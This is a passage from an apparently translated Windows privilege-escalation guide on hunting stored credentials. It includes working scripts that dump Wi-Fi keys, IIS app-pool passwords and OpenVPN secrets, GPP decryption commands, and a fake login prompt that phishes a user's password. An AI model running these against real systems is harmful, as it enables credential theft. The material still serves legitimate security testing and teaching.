PS C:\> $credential = Import-Clixml -Path 'C:\pass.xml'
PS C:\> $credential.GetNetworkCredential().username

john

PS C:\htb> $credential.GetNetworkCredential().password

JustAPWD!
```

### <span class="translation-source-anchor" id="wifi"></span>Wi-Fi

```bash
#List saved Wifi using
netsh wlan show profile
#To get the clear-text password use
netsh wlan show profile <SSID> key=clear
#Oneliner to extract all wifi passwords
cls & echo. & for /f "tokens=3,* delims=: " %a in ('netsh wlan show profiles ^| find "Profile "') do @echo off > nul & (netsh wlan show profiles name="%b" key=clear | findstr "SSID Cipher Content" | find /v "Number" & echo.) & @echo on*
```

### <span class="translation-source-anchor" id="saved-rdp-connections"></span>Sačuvane RDP veze

Možete ih pronaći na `HKEY_USERS\<SID>\Software\Microsoft\Terminal Server Client\Servers\`\
i u `HKCU\Software\Microsoft\Terminal Server Client\Servers\`

### <span class="translation-source-anchor" id="nedavno-pokrenute-komande"></span><span class="translation-source-anchor" id="recently-run-commands"></span>Nedavno izvršene komande

```
HCU\<SID>\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RunMRU
HKCU\<SID>\SOFTWARE\Microsoft\Windows\CurrentVersion\Explorer\RunMRU
```

### <span class="translation-source-anchor" id="menadžer-akreditiva-za-udaljenu-radnu-površinu"></span><span class="translation-source-anchor" id="remote-desktop-credential-manager"></span>**Менаџер акредитива за удаљену радну површину**

```
%localappdata%\Microsoft\Remote Desktop Connection Manager\RDCMan.settings
```

Koristite modul **Mimikatz** `dpapi::rdg` uz odgovarajuće `/masterkey` da biste **dešifrovali sve .rdg datoteke**\
Možete **izdvojiti mnoge DPAPI master ključeve** iz memorije pomoću Mimikatz modula `sekurlsa::dpapi`

**mRemoteNG koristi drugačije skladište konekcija.** Pregledajte čitljive XML datoteke pod `%APPDATA%\mRemoteNG` i u korisničkoj fascikli Documents, uključujući datoteke sa običnim imenima kao što je `config.xml`. Utvrdite šemu konekcija i šifrovane atribute `Password` pre nego što neku XML datoteku smatrate tragom za pronalaženje kredencijala. Sačuvana vrednost nije DPAPI/RDCMan lozinka; mogućnost njenog otkrivanja zavisi od podešavanja šifrovanja datoteke i od toga da li je korišćena prilagođena glavna lozinka. Izbegavajte ispisivanje šifrovanih vrednosti tokom opsežnog pretraživanja.

**Izvezene datoteke profila Remote Desktop Plus** mogu biti čitljive i u korisničkim direktorijumima ili deljenoj fascikli za administraciju. Starija izvezena datoteka `profiles.xml` sadrži stavke `Data/Profile` sa elementima `ProfileName`, `Password` i `Secure`. Element lozinke koji nije prazan smatrajte tragom za pronalaženje kredencijala, ali ga nemojte ispisivati niti pretpostavljati da je u obliku običnog teksta: [proizvođač napominje](https://www.donkz.nl/) da zaštita profila može biti vezana za nalog i računar na kojima je profil napravljen ili manje strogo podešena. Proverite poreklo datoteke i uslove za otkrivanje lozinke pre nego što se oslonite na nju.

### <span class="translation-source-anchor" id="sticky-notes"></span>Lepljive beleške

Ljudi često koriste aplikaciju StickyNotes na Windows radnim stanicama da **čuvaju lozinke** i druge informacije, ne shvatajući da je reč o datoteci baze podataka. Ova datoteka se nalazi na putanji `C:\Users\<user>\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite` i uvek je vredi potražiti i pregledati.

Ljudi ponekad čuvaju lozinke i druge informacije u aplikacijama za lepljive beleške. Microsoftova paketna aplikacija Sticky Notes obično čuva beleške na putanji `C:\Users\<user>\AppData\Local\Packages\Microsoft.MicrosoftStickyNotes_8wekyb3d8bbwe\LocalState\plum.sqlite`; starije ili drugačije aplikacije mogu koristiti druga skladišta u korisničkom profilu, uključujući LevelDB. Utvrdite koja je aplikacija instalirana i koji format skladištenja koristi pre nego što odsustvo SQLite datoteke protumačite kao odsustvo beležaka.

Ako Sticky Notes koristi SQLite evidentiranje sa upisom unapred, kopija same datoteke `plum.sqlite` može izostaviti nedavno potvrđene beleške. Sačuvajte odgovarajuću datoteku `plum.sqlite-wal` uz konzistentnu kopiju baze podataka i uključite `plum.sqlite-shm` kada je dostupna; indeks deljene memorije može se ponovo izgraditi, ali WAL je deo trajnog stanja baze podataka. Pogledajte [SQLite dokumentaciju o WAL-u](https://www.sqlite.org/wal.html). Beleška koja sadrži ime naloga ili lozinku samo je trag za pronalaženje kredencijala: zasebno proverite nalog, dozvoljeni pristup i ponovnu upotrebu lozinke. Šifrovani zapis iz menadžera lozinki dodatno zahteva stvarni ključ za dešifrovanje i tumačenje specifično za aplikaciju pre nego što može da potvrdi mogućnost prijavljivanja sa višim privilegijama.

### AppCmd.exe

**Imajte u vidu da za otkrivanje lozinki pomoću AppCmd.exe morate biti Administrator i raditi na visokom nivou integriteta.**\
**AppCmd.exe** se nalazi u direktorijumu `%systemroot%\system32\inetsrv\`.\
Ako ova datoteka postoji, moguće je da su neki **kredencijali** konfigurisani i da se mogu **otkriti**.

Ovaj kod je preuzet iz [**PowerUP**](https://github.com/PowerShellMafia/PowerSploit/blob/master/Privesc/PowerUp.ps1):

```bash
function Get-ApplicationHost {
    $OrigError = $ErrorActionPreference
    $ErrorActionPreference = "SilentlyContinue"

    # Check if appcmd.exe exists
    if (Test-Path  ("$Env:SystemRoot\System32\inetsrv\appcmd.exe")) {
        # Create data table to house results
        $DataTable = New-Object System.Data.DataTable

        # Create and name columns in the data table
        $Null = $DataTable.Columns.Add("user")
        $Null = $DataTable.Columns.Add("pass")
        $Null = $DataTable.Columns.Add("type")
        $Null = $DataTable.Columns.Add("vdir")
        $Null = $DataTable.Columns.Add("apppool")

        # Get list of application pools
        Invoke-Expression "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppools /text:name" | ForEach-Object {

            # Get application pool name
            $PoolName = $_

            # Get username
            $PoolUserCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppool " + "`"$PoolName`" /text:processmodel.username"
            $PoolUser = Invoke-Expression $PoolUserCmd

            # Get password
            $PoolPasswordCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list apppool " + "`"$PoolName`" /text:processmodel.password"
            $PoolPassword = Invoke-Expression $PoolPasswordCmd

            # Check if credentials exists
            if (($PoolPassword -ne "") -and ($PoolPassword -isnot [system.array])) {
                # Add credentials to database
                $Null = $DataTable.Rows.Add($PoolUser, $PoolPassword,'Application Pool','NA',$PoolName)
            }
        }

        # Get list of virtual directories
        Invoke-Expression "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir /text:vdir.name" | ForEach-Object {

            # Get Virtual Directory Name
            $VdirName = $_

            # Get username
            $VdirUserCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir " + "`"$VdirName`" /text:userName"
            $VdirUser = Invoke-Expression $VdirUserCmd

            # Get password
            $VdirPasswordCmd = "$Env:SystemRoot\System32\inetsrv\appcmd.exe list vdir " + "`"$VdirName`" /text:password"
            $VdirPassword = Invoke-Expression $VdirPasswordCmd

            # Check if credentials exists
            if (($VdirPassword -ne "") -and ($VdirPassword -isnot [system.array])) {
                # Add credentials to database
                $Null = $DataTable.Rows.Add($VdirUser, $VdirPassword,'Virtual Directory',$VdirName,'NA')
            }
        }

        # Check if any passwords were found
        if( $DataTable.rows.Count -gt 0 ) {
            # Display results in list view that can feed into the pipeline
            $DataTable |  Sort-Object type,user,pass,vdir,apppool | Select-Object user,pass,type,vdir,apppool -Unique
        }
        else {
            # Status user
            Write-Verbose 'No application pool or virtual directory passwords were found.'
            $False
        }
    }
    else {
        Write-Verbose 'Appcmd.exe does not exist in the default location.'
        $False
    }
    $ErrorActionPreference = $OrigError
}
```

### SCClient / SCCM

Proverite da li `C:\Windows\CCM\SCClient.exe` postoji .\
Instalacioni programi se **pokreću sa SYSTEM privilegijama**, a mnogi su podložni **DLL Sideloading-u (informacije sa** [**https://github.com/enjoiz/Privesc**](https://github.com/enjoiz/Privesc)**).**

```bash
$result = Get-WmiObject -Namespace "root\ccm\clientSDK" -Class CCM_Application -Property * | select Name,SoftwareVersion
if ($result) { $result }
else { Write "Not Installed." }
```

## <span class="translation-source-anchor" id="datoteke-i-registrator-akreditivi"></span><span class="translation-source-anchor" id="files-and-registry-credentials"></span>Datoteke i registar (akreditivi)

### <span class="translation-source-anchor" id="artefakti-akreditiva-alata-za-podršku-u-registratoru"></span><span class="translation-source-anchor" id="support-tool-registry-credential-artifacts"></span>Tragovi akreditiva alata za udaljenu podršku u registru

Neke starije instalacije alata za udaljenu podršku čuvaju nazive vrednosti povezanih sa lozinkama pod fiksnim ključevima registra aplikacije. Na primer, kod TeamViewer-a je `SecurityPasswordAES` označavao konfigurisanu statičku lozinku za sesiju u verzijama pre 9, prema [objašnjenju ključeva registra koje je objavio proizvođač](https://community.teamviewer.com/English/discussion/82264/specification-on-cve-2019-18988). Naziv vrednosti je samo polazna tačka za proveru: pre procene tog akreditiva proverite instaliranu verziju, podatke vrednosti koje je moguće pročitati, format i trenutno ponašanje autentifikacije. Prelazak sa lozinke za udaljenu podršku na Windows nalog sa višim privilegijama dodatno zahteva da se ista lozinka zaista koristi i da postoji ovlašćenje za taj nalog. Ne uključujte šifrovani tekst i otkrivene lozinke u izlaz rutinskog nabrajanja.

### <span class="translation-source-anchor" id="shared-spreadsheets-with-protected-sheets"></span>Deljene tabele sa zaštićenim listovima

Ako sumnjate da dostupna deljena radna sveska sadrži podatke o nalozima, razlikujte **šifrovanje datoteke** od zaštite radnog lista ili skrivenih kolona. [Microsoft navodi](https://support.microsoft.com/en-us/excel/protection-and-security-in-excel) da zaštita radnog lista kontroliše uređivanje i nije bezbednosna funkcija; ona sama po sebi ne znači da je sadržaj radne sveske šifrovan. Pregledajte samo ovlašćeno dostupne, relevantne datoteke i izbegavajte ispisivanje mogućih tajni tokom opsežnog nabrajanja. Putanja `.xlsx` koju je moguće pročitati, zaštićen list ili skrivena kolona sami po sebi ne dokazuju da akreditivi postoje niti da bilo koji nalog ima više privilegije; zasebno proverite stvarne podatke i trenutna prava naloga.

### <span class="translation-source-anchor" id="sačuvane-zakrpe-izmena-ci-servera"></span><span class="translation-source-anchor" id="ci-server-retained-change-patches"></span>Sačuvane zakrpe izmena na CI serveru

CI server može da sačuva dostavljene izmene izvornog koda u svom direktorijumu podataka čak i po završetku build-a. [TeamCity dokumentuje](https://www.jetbrains.com/help/teamcity/teamcity-data-directory.html) `system/changes` kao mesto za čuvanje izmena pri udaljenom pokretanju; direktorijum podataka može biti konfigurisan i ne mora se nalaziti pod `ProgramData`. Zakrpa koju je moguće pročitati može sačuvati uklonjene ili dodate reference na datoteku sa akreditivima, ključ za šifrovanje ili skriptu koja koristi oboje. Na primer, za PowerShell tok rada sa `ConvertTo-SecureString -Key` potreban je AES ključ, kao i šifrovani niz; [Microsoft dokumentuje](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertfrom-securestring) da se ključ zadaje zasebno. Najpre pregledajte samo nazive dostupnih zakrpa, a zatim, uz odgovarajuće ovlašćenje, pregledajte relevantan sadržaj bez ispisivanja tajni u izlaz rutinskog nabrajanja. Putanja zakrpe, šifrovana vrednost ili referenca na ključ sami po sebi ne dokazuju postojanje važećeg akreditiva niti pristupa sa višim privilegijama. Ograničite ACL-ove direktorijuma podataka i ne unosite tajne u izmene za build.

### <span class="translation-source-anchor" id="prilagođeno-menjanje-lozinke-lokalnog-administratora"></span><span class="translation-source-anchor" id="custom-local-administrator-password-rotation"></span>Prilagođena rotacija lozinke lokalnog administratora

Sopstveni program za rotaciju lozinki može čuvati šifrovanu lozinku lokalnog administratora u lokalnom servisu, dok akreditive za svoje skladište podataka drži u čitljivoj datoteci `.env` ili pored izvršne datoteke programa za ažuriranje. Zajedno pregledajte zakazani zadatak tog programa, nalog, ACL-ove konfiguracije, servis koji osluškuje i dozvole za skladište podataka. Skladištu podataka dostupnom samo preko loopback interfejsa i dalje može pristupiti lokalni korisnik koji ima važeće akreditive, ali sama autentifikacija ne dokazuje da ima dozvolu da čita relevantne zapise. Ako su početna vrednost za šifrovanje ili materijal ključa dostupni pored šifrovanog teksta, pregledajte tačan način izvođenja ključa pre nego što se pouzdate u šifrovanje. Šema koja deterministički izvodi AES ključ iz izložene početne vrednosti pomoću Go paketa [`math/rand`](https://pkg.go.dev/math/rand) nije pogodna za zaštitu te lozinke; Go dokumentacija navodi da taj paket nije primeren za generisanje slučajnih vrednosti u bezbednosno osetljivim slučajevima. Pre nego što otkrivenu lozinku smatrate putem za eskalaciju privilegija, potvrdite da je i dalje važeća i da pripada nalogu iz lokalne grupe Administrators. Zakazani zadatak, putanja `.env` ili šifrovani blok podataka sami po sebi ne dokazuju nijedan od tih uslova. Ne uključujte lozinke i materijal ključa u izlaz rutinskog nabrajanja.

Za upravljanje lozinkama lokalnih administratora koristite [Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-concepts-overview). Njegovo skladište zasnovano na direktorijumu ili platformi Entra i kontrole pristupa razlikuju se od prilagođenog lokalnog skladišta podataka; [Elasticsearch uloge](https://www.elastic.co/guide/en/elasticsearch/reference/current/authorization.html/) takođe određuju da li autentifikovani korisnik skladišta podataka može da čita određeni indeks.

### <span class="translation-source-anchor" id="arhive-dodataka-java-servera-i-ponovna-upotreba-akreditiva"></span><span class="translation-source-anchor" id="java-server-plugin-archives-and-credential-reuse"></span>Arhive pluginova Java servera i ponovna upotreba akreditiva

Neki pluginovi Java servera distribuiraju se kao JAR arhive u serverovom direktorijumu `plugins`. Prilagođeni plugin koji je moguće pročitati može sadržati konfiguraciju ili bajtkod sa ugrađenim akreditivom servisa. Pregledajte arhivu samo kada ste za to ovlašćeni i ne uključujte otkrivene tajne u izlaz rutinskog nabrajanja. Sama putanja plugina ne dokazuje da tajna postoji, a otkrivena lozinka servisa vodi do viših privilegija samo ako važi i za nalog sa višim privilegijama. Proverite relevantne ACL-ove datoteka i zamenite ponovo korišćene akreditive zasebnim tajnama. Za raspored direktorijuma pogledajte [PaperMC vodič za instaliranje pluginova](https://docs.papermc.io/paper/adding-plugins/), a za sadržaj arhiva [Oracle dokumentaciju za JAR](https://docs.oracle.com/javase/8/docs/technotes/guides/jar/index.html).

### <span class="translation-source-anchor" id="akreditivi-ugrađene-baze-podataka-openfire-a"></span><span class="translation-source-anchor" id="openfire-embedded-database-credentials"></span>Akreditivi ugrađene baze podataka u Openfire-u

Openfire instalacija koja koristi ugrađenu bazu podataka može čuvati `openfire.script` pod `Openfire\embedded-db`. Ako trenutni nalog može da je pročita, zajedno pregledajte zapise `OFUSER` i svojstvo `passwordKey`. Openfire-ova [dokumentacija o dobavljaču korisnika](https://download.igniterealtime.org/openfire/docs/latest/documentation/javadoc/org/jivesoftware/openfire/user/DefaultUserProvider.html) navodi da se lozinke mogu čuvati kao običan tekst ili šifrovane ključem koji se nalazi u tom svojstvu. Otkrivena lozinka je značajna za eskalaciju privilegija samo ako i dalje važi za identitet sa višim privilegijama; sam naziv datoteke ne dokazuje ni pristup za čitanje ni ponovnu upotrebu akreditiva. Putanja je polazna tačka za pregled, zato ne uključujte sadržaj baze podataka i akreditive u izlaz rutinskog nabrajanja.

Zasebna datoteka `Openfire\conf\openfire.xml` može otkriti konfigurisane portove administrativne konzole i interfejs za koji je vezana čak i kada se koristi spoljna baza podataka. Openfire često vezuje administrativnu konzolu za loopback interfejs; lokalni nalog i dalje može da pristupi toj adresi ako servis osluškuje. Zajedno proverite servis koji zaista osluškuje, ovlašćenu administratorsku ulogu, pravila za otpremanje pluginova i identitet Openfire servisa. Administrator koji može da instalira plugin može omogućiti da se kod plugina izvršava u kontekstu servisa, koji može imati veoma visoke privilegije kada se servis izvršava kao LocalSystem. Poklapanje lozinke naloga ili čitljiva putanja konfiguracije sami po sebi ne dokazuju pristup administrativnoj konzoli niti izvršavanje koda. Pogledajte proizvođačev [vodič za instalaciju i upravljanje pluginovima](https://download.igniterealtime.org/openfire/docs/latest/documentation/install-guide.html) i [svojstvo API-ja za otpremanje pluginova](https://download.igniterealtime.org/openfire/docs/latest/documentation/javadoc/org/jivesoftware/admin/servlet/PluginServlet.html).

### <span class="translation-source-anchor" id="forensic-management-server-configuration"></span>Konfiguracija servera za forenzičko upravljanje

Konfiguracije Velociraptor servera, često nazvane `server.config.yaml`, mogu sadržati `CA.private_key` internog CA. Ako korisnik sa nižim privilegijama može da pročita taj ključ, možda može da izda API klijentski sertifikat. Da li to vodi do viših privilegija zavisi od korisničkih uloga na serveru, dostupnosti API-ja i identiteta pod kojim se izvršava server ili ciljni agent. Klijentska konfiguracija sadrži drugačiji materijal; njeno pronalaženje ne znači da postoji pristup CA servera. U nekim instalacijama privatni ključ CA čuva se van mreže, pa ni čitljiva konfiguracija servera ne mora sadržati ključ za potpisivanje.

Na Windows serveru pregledajte ACL **serverske** konfiguracije u instalacionom direktorijumu i svih zaštićenih rezervnih kopija. Jedna moguća lokacija je `%ProgramFiles%\VelociraptorServer\server.config.yaml`; ako se razlikuje, koristite putanju konfigurisanu za servis. Potvrdite da trenutni identitet može da pročita datoteku i da je `CA.private_key` zaista prisutan. Izbegavajte ispisivanje privatnog ključa u logove ili izlaz nabrajanja. Proizvođačev postupak `config api_client` koristi CA ključ za izdavanje klijentskog sertifikata, ali je potrebna i odgovarajuća uloga na serveru; njeno kreiranje ili menjanje može zahtevati pristup skladištu podataka za pisanje ili ponovno pokretanje. Postojeći privilegovani identitet na serveru može pružiti put do viših privilegija čak i kada to pisanje nije dostupno. API upiti sa pravima za izvršavanje pokreću se u odgovarajućem kontekstu servera ili agenta, koji može imati veoma visoke privilegije.

Zaštitite konfiguraciju servera i rezervne kopije restriktivnim ACL-ovima, držite CA ključ za potpisivanje van mreže gde god je moguće i ograničite API uloge i pristup servisu koji osluškuje. Pogledajte [Velociraptor API dokumentaciju](https://docs.velociraptor.app/docs/server_automation/server_api/) i [smernice za bezbednosnu konfiguraciju](https://docs.velociraptor.app/docs/deployment/security/).

### <span class="translation-source-anchor" id="putty-creds"></span>PuTTY akreditivi

```bash
reg query "HKCU\Software\SimonTatham\PuTTY\Sessions" /s | findstr "HKEY_CURRENT_USER HostName PortNumber UserName PublicKeyFile PortForwardings ConnectionSharing ProxyPassword ProxyUsername" #Check the values saved in each session, user/password could be there
```

Solar-PuTTY je zaseban menadžer sesija. Njegovo izvorno šifrovano skladište može se nalaziti na `%APPDATA%\SolarWinds\FreeTools\Solar-PuTTY\data.dat`, dok izvezena rezervna kopija sesija može imati naziv `sessions-backup.dat` i biti sačuvana na drugom mestu. [SolarWindsov vodič za izvoz](https://thwack.solarwinds.com/discussion/comment/115591) navodi da su izvezene datoteke šifrovane lozinkom i da mogu sadržati sesije, ključeve, skripte, oznake i odnose; njegov [forum za podršku](https://thwack.solarwinds.com/discussion/4520/saved-session-lost) navodi gde se nalazi izvorno skladište. Prvo proverite dozvole za pristup datotekama i putanje. Pronalaženje bilo koje od tih datoteka ne otkriva njenu lozinku niti dokazuje da su sačuvani pristupni podaci i dalje važeći ili da omogućavaju više privilegije.

### <span class="translation-source-anchor" id="putty-ssh-host-keys"></span>Putty SSH ključevi hostova

```
reg query HKCU\Software\SimonTatham\PuTTY\SshHostKeys\
```

### <span class="translation-source-anchor" id="ssh-keys-in-registry"></span>SSH ključevi u registru

SSH privatni ključevi mogu se čuvati u ključu registra `HKCU\Software\OpenSSH\Agent\Keys`, pa bi trebalo da proverite da li se tamo nalazi nešto zanimljivo:

```bash
reg query 'HKEY_CURRENT_USER\Software\OpenSSH\Agent\Keys'
```

Ako pronađete bilo kakav unos na toj putanji, verovatno je reč o sačuvanom SSH ključu. Čuva se u šifrovanom obliku, ali se može lako dešifrovati pomoću [https://github.com/ropnop/windows_sshagent_extract](https://github.com/ropnop/windows_sshagent_extract).\
Više informacija o ovoj tehnici možete pronaći ovde: [https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent/)<sup>[[37]](#references)</sup>

Ako servis `ssh-agent` nije pokrenut i želite da se automatski pokreće pri podizanju sistema, pokrenite:

```bash
Get-Service ssh-agent | Set-Service -StartupType Automatic -PassThru | Start-Service
```

> [!TIP]
> Izgleda da ova tehnika više ne funkcioniše. Pokušao sam da napravim nekoliko SSH ključeva, dodam ih pomoću `ssh-add` i prijavim se na računar putem SSH-a. Registarski ključ HKCU\Software\OpenSSH\Agent\Keys ne postoji, a procmon nije zabeležio upotrebu `dpapi.dll` tokom autentifikacije asimetričnim ključem.

### <span class="translation-source-anchor" id="datoteke-za-automatsku-instalaciju"></span><span class="translation-source-anchor" id="unattended-files"></span>Datoteke za nenadziranu instalaciju

```
C:\Windows\sysprep\sysprep.xml
C:\Windows\sysprep\sysprep.inf
C:\Windows\sysprep.inf
C:\Windows\Panther\Unattended.xml
C:\Windows\Panther\Unattend.xml
C:\Windows\Panther\Unattend\Unattend.xml
C:\Windows\Panther\Unattend\Unattended.xml
C:\Windows\System32\Sysprep\unattend.xml
C:\Windows\System32\Sysprep\unattended.xml
C:\unattend.txt
C:\unattend.inf
dir /s *sysprep.inf *sysprep.xml *unattended.xml *unattend.xml *unattend.txt 2>nul
```

Ove datoteke možete potražiti i pomoću **metasploit** modula: _post/windows/gather/enum_unattend_

Primer sadržaja:

```xml
<component name="Microsoft-Windows-Shell-Setup" publicKeyToken="31bf3856ad364e35" language="neutral" versionScope="nonSxS" processorArchitecture="amd64">
    <AutoLogon>
     <Password>U2VjcmV0U2VjdXJlUGFzc3dvcmQxMjM0Kgo==</Password>
     <Enabled>true</Enabled>
     <Username>Administrateur</Username>
    </AutoLogon>

    <UserAccounts>
     <LocalAccounts>
      <LocalAccount wcm:action="add">
       <Password>*SENSITIVE*DATA*DELETED*</Password>
       <Group>administrators;users</Group>
       <Name>Administrateur</Name>
      </LocalAccount>
     </LocalAccounts>
    </UserAccounts>
```

### <span class="translation-source-anchor" id="sam-i-system-rezervne-kopije"></span><span class="translation-source-anchor" id="sam--system-backups"></span>Rezervne kopije SAM & SYSTEM

```bash
# Usually %SYSTEMROOT% = C:\Windows
%SYSTEMROOT%\repair\SAM
%SYSTEMROOT%\System32\config\RegBack\SAM
%SYSTEMROOT%\System32\config\SAM
%SYSTEMROOT%\repair\system
%SYSTEMROOT%\System32\config\SYSTEM
%SYSTEMROOT%\System32\config\RegBack\system
```

Čitljive rezervne datoteke Windows Imaging (`.wim`) mogu da sadrže i vanmrežne hive datoteke `SAM`, `SECURITY` i `SYSTEM`. Dajte prednost lokalno dostupnim direktorijumima sa rezervnim kopijama ili slikama i pregledajte **nazive datoteka unutar slike** pre nego što bilo šta izdvojite; samo ime datoteke `.wim` ne dokazuje da su hive datoteke dostupne, a uobičajene slike `install.wim`, `boot.wim` i slike za oporavak često su lažni tragovi. SMB deljeni resurs je zaseban put pristupa i treba ga proveravati samo ako je taj resurs obuhvaćen opsegom provere. Pogledajte Microsoftova [uputstva za Windows slike](https://learn.microsoft.com/en-us/windows-hardware/manufacture/desktop/work-with-windows-images) i [referencu za registry hive datoteke](https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-hives).

### <span class="translation-source-anchor" id="akreditivi-u-oblaku"></span><span class="translation-source-anchor" id="cloud-credentials"></span>Akreditivi za oblak

```bash
#From user home
.aws\credentials
AppData\Roaming\gcloud\credentials.db
AppData\Roaming\gcloud\legacy_credentials
AppData\Roaming\gcloud\access_tokens.db
.azure\accessTokens.json
.azure\azureProfile.json
```

### McAfee SiteList.xml

Potražite datoteku pod nazivom **SiteList.xml**

### <span class="translation-source-anchor" id="cached-gpp-password"></span>Keširana GPP lozinka

Ranije je postojala funkcija koja je omogućavala postavljanje prilagođenih lokalnih administratorskih naloga na grupu računara putem Group Policy Preferences (GPP). Međutim, ovaj metod je imao ozbiljne bezbednosne nedostatke. Prvo, svaki korisnik domena mogao je da pristupi objektima Group Policy Objects (GPOs), koji su čuvani kao XML datoteke u SYSVOL-u. Drugo, svaki autentifikovani korisnik mogao je da dešifruje lozinke u tim GPP-ovima, šifrovane algoritmom AES256 pomoću javno dokumentovanog podrazumevanog ključa. To je predstavljalo ozbiljan rizik jer je korisnicima moglo da omogući sticanje povišenih privilegija.

Da bi se taj rizik ublažio, razvijena je funkcija koja pretražuje lokalno keširane GPP datoteke sa poljem „cpassword” koje nije prazno. Kada pronađe takvu datoteku, funkcija dešifruje lozinku i vraća prilagođeni PowerShell objekat. Taj objekat sadrži podatke o GPP-u i lokaciji datoteke, što pomaže u prepoznavanju i otklanjanju ove bezbednosne ranjivosti.

Potražite ove datoteke u `C:\ProgramData\Microsoft\Group Policy\history` ili u _**C:\Documents and Settings\All Users\Application Data\Microsoft\Group Policy\history** (pre verzije W Vista)_:

- Groups.xml
- Services.xml
- Scheduledtasks.xml
- DataSources.xml
- Printers.xml
- Drives.xml

**Da biste dešifrovali cPassword:**

```bash
#To decrypt these passwords you can decrypt it using
gpp-decrypt j1Uyj3Vx8TY9LtLZil2uAuZkFQA/4latT76ZwgdHdhw
```

Korišćenje alata crackmapexec za pribavljanje lozinki:

```bash
crackmapexec smb 10.10.10.10 -u username -p pwd -M gpp_autologin
```

### <span class="translation-source-anchor" id="iis-web-config"></span>IIS veb-konfiguracija

```bash
Get-Childitem –Path C:\inetpub\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
```

```bash
C:\Windows\Microsoft.NET\Framework64\v4.0.30319\Config\web.config
type C:\Windows\Microsoft.NET\Framework644.0.30319\Config\web.config | findstr connectionString
C:\inetpub\wwwroot\web.config
```

```bash
Get-Childitem –Path C:\inetpub\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
Get-Childitem –Path C:\xampp\ -Include web.config -File -Recurse -ErrorAction SilentlyContinue
```

Primer datoteke web.config sa akreditivima:

```xml
<authentication mode="Forms">
    <forms name="login" loginUrl="/admin">
        <credentials passwordFormat = "Clear">
            <user name="Administrator" password="SuperAdminPassword" />
        </credentials>
    </forms>
</authentication>
```

### <span class="translation-source-anchor" id="backup-arhive-u-iis-webroot-u"></span><span class="translation-source-anchor" id="backup-archives-in-an-iis-webroot"></span>Rezervne arhive u IIS webroot direktorijumu

Stara ZIP rezervna kopija smeštena direktno u webroot direktorijum iz kog se poslužuju datoteke može otkriti ranije konfiguracione datoteke i akreditive koji se mogu ponovo koristiti. Proverite podešenu fizičku putanju sajta i da li je arhiva zaista dostupna preko HTTP-a pre nego što je smatrate izloženom. Podrazumevana putanja `C:\inetpub\wwwroot` samo je mogući kandidat. Brz lokalni pregled može da prikaže nazive i veličine bez otvaranja arhiva:

```powershell
Get-ChildItem -LiteralPath 'C:\inetpub\wwwroot' -File -Filter '*.zip' -ErrorAction SilentlyContinue |
  Where-Object Name -Match 'backup' | Select-Object Name, Length
```

Naziv arhive ne dokazuje da ona sadrži tajnu niti da pronađeni akreditiv daje viša ovlašćenja.

### <span class="translation-source-anchor" id="openvpn-credentials"></span>OpenVPN akreditivi

```csharp
Add-Type -AssemblyName System.Security
$keys = Get-ChildItem "HKCU:\Software\OpenVPN-GUI\configs"
$items = $keys | ForEach-Object {Get-ItemProperty $_.PsPath}

foreach ($item in $items)
{
  $encryptedbytes=$item.'auth-data'
  $entropy=$item.'entropy'
  $entropy=$entropy[0..(($entropy.Length)-2)]

  $decryptedbytes = [System.Security.Cryptography.ProtectedData]::Unprotect(
    $encryptedBytes,
    $entropy,
    [System.Security.Cryptography.DataProtectionScope]::CurrentUser)

  Write-Host ([System.Text.Encoding]::Unicode.GetString($decryptedbytes))
}
```

### <span class="translation-source-anchor" id="logs"></span>Evidencije

```bash
# IIS
C:\inetpub\logs\LogFiles\*

#Apache
Get-Childitem –Path C:\ -Include access.log,error.log -File -Recurse -ErrorAction SilentlyContinue
```

### <span class="translation-source-anchor" id="zatražite-pristupne-podatke"></span><span class="translation-source-anchor" id="ask-for-credentials"></span>Zatražite akreditive

Uvek možete **zatražiti od korisnika da unese svoje akreditive ili čak akreditive drugog korisnika** ako mislite da ih možda zna (imajte na umu da je direktno **traženje** **akreditiva** od klijenta zaista **rizično**):

```bash
$cred = $host.ui.promptforcredential('Failed Authentication','',[Environment]::UserDomainName+'\'+[Environment]::UserName,[Environment]::UserDomainName); $cred.getnetworkcredential().password
$cred = $host.ui.promptforcredential('Failed Authentication','',[Environment]::UserDomainName+'\\'+'anotherusername',[Environment]::UserDomainName); $cred.getnetworkcredential().password

#Get plaintext
$cred.GetNetworkCredential() | fl
```

### <span class="translation-source-anchor" id="mogući-nazivi-datoteka-koji-sadrže-pristupne-podatke"></span><span class="translation-source-anchor" id="possible-filenames-containing-credentials"></span>**Mogući nazivi datoteka koje sadrže akreditive**

Poznate datoteke koje su nekada sadržale **lozinke** u **običnom tekstu** ili u formatu **Base64**

```bash
$env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history
vnc.ini, ultravnc.ini, *vnc*
web.config
php.ini httpd.conf httpd-xampp.conf my.ini my.cnf (XAMPP, Apache, PHP)
SiteList.xml #McAfee
ConsoleHost_history.txt #PS-History
*.gpg
*.pgp
*config*.php
elasticsearch.y*ml
kibana.y*ml
*.p12
*.der
*.csr
*.cer
known_hosts
id_rsa
id_dsa
*.ovpn
anaconda-ks.cfg
hostapd.conf
rsyncd.conf
cesi.conf
supervisord.conf
tomcat-users.xml
*.kdbx
*.psafe3
KeePass.config
Ntds.dit
SAM
SYSTEM
FreeSSHDservice.ini
access.log
error.log
server.xml
ConsoleHost_history.txt
setupinfo
setupinfo.bak
key3.db         #Firefox
key4.db         #Firefox
places.sqlite   #Firefox
"Login Data"    #Chrome
Cookies         #Chrome
Bookmarks       #Chrome
History         #Chrome
TypedURLsTime   #IE
TypedURLs       #IE
%SYSTEMDRIVE%\pagefile.sys
%WINDIR%\debug\NetSetup.log
%WINDIR%\repair\sam
%WINDIR%\repair\system
